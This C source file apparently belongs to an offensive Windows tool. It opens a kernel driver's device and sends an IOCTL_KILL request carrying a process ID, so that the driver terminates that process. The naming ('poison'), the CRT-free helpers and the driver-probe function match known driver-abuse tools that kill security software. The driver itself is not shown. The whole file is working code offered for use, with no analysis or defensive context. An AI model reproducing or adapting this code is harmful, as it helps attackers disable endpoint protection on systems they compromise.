#include "poison.h"
#include "log.h"

// ---------------------------------------------------------------
// Internal: convert DWORD to ASCII digits (no CRT)
// Returns number of characters written, 0 on failure
// ---------------------------------------------------------------
static int DwordToStrA(DWORD value, char* buf, int bufSize)
{
    if (!buf || bufSize <= 0)
        return 0;

    char tmp[16];
    int  len = 0;

    if (value == 0)
    {
        tmp[len++] = '0';
    }
    else
    {
        DWORD v = value;
        while (v > 0 && len < (int)sizeof(tmp))
        {
            tmp[len++] = (char)('0' + (v % 10));
            v /= 10;
        }
    }

    if (len >= bufSize)
        return 0;

    for (int i = 0; i < len; ++i)
        buf[i] = tmp[len - 1 - i];
    buf[len] = '\0';

    return len;
}

// ---------------------------------------------------------------
// Internal: ASCII strlen without CRT
// ---------------------------------------------------------------
static DWORD StrLenA_Pure(const char* s)
{
    DWORD n = 0;
    while (s && *s++) ++n;
    return n;
}

DWORD TryOpenDriver()
{
    HANDLE hDevice = CreateFileW(
        DEVICE_PATH,
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );

    if (hDevice == INVALID_HANDLE_VALUE)
    {
        return 0;
    }
    CloseHandle(hDevice);

    return 1;
}


// ---------------------------------------------------------------
DWORD poison(DWORD pid)
{
    LogInfo(L"poison: opening device %s", DEVICE_PATH);

    HANDLE hDevice = CreateFileW(
        DEVICE_PATH,
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );

    if (hDevice == INVALID_HANDLE_VALUE)
    {
        LogError(L"poison: CreateFileW failed to open device", GetLastError());
        return 1;
    }
    LogVerbose(L"poison: device opened successfully");

    // --- Convert PID to ASCII string for the IOCTL payload ---
    char pidStr[16] = { 0 };
    if (DwordToStrA(pid, pidStr, sizeof(pidStr)) == 0)
    {
        LogErrorMsg(L"poison: failed to convert PID %u to string", pid);
        CloseHandle(hDevice);
        return 1;
    }
    LogVerbose(L"poison: IOCTL payload = '%S'", pidStr);

    // --- Send IOCTL_KILL ---
    char  output[16] = { 0 };
    DWORD bytesReturned = 0;
    DWORD sendLen = StrLenA_Pure(pidStr) + 1; // Include null terminator

    LogInfo(L"poison: sending IOCTL_KILL (0x%08X) for PID %u", IOCTL_KILL, pid);

    if (!DeviceIoControl(
        hDevice,
        IOCTL_KILL,
        pidStr, sendLen,
        output, sizeof(output),
        &bytesReturned,
        NULL))
    {
        LogError(L"poison: DeviceIoControl (IOCTL_KILL) failed", GetLastError());
        CloseHandle(hDevice);
        return 1;
    }

    // Convert ASCII driver response to wide for logging
    WCHAR wOutput[32] = { 0 };
    MultiByteToWideChar(CP_ACP, 0, output, (int)sizeof(output), wOutput, 32);
    LogVerbose(L"poison: driver response (%u bytes): %s", bytesReturned, wOutput);

    CloseHandle(hDevice);

    LogMinimal(L"poison: PID %u terminated successfully", pid);
    return 0;
}



// ---------------------------------------------------------------
BOOL PoisonPid(int pid)
{
    if (pid <= 0)
    {
        LogErrorMsg(L"PoisonPid: invalid PID %d", pid);
        return FALSE;
    }

    LogInfo(L"Calling poison() for PID %d", pid);

    DWORD result = poison(pid);

    LogMinimal(L"poison(%d) returned 0x%08X", pid, result);
    return (result == 0);
}
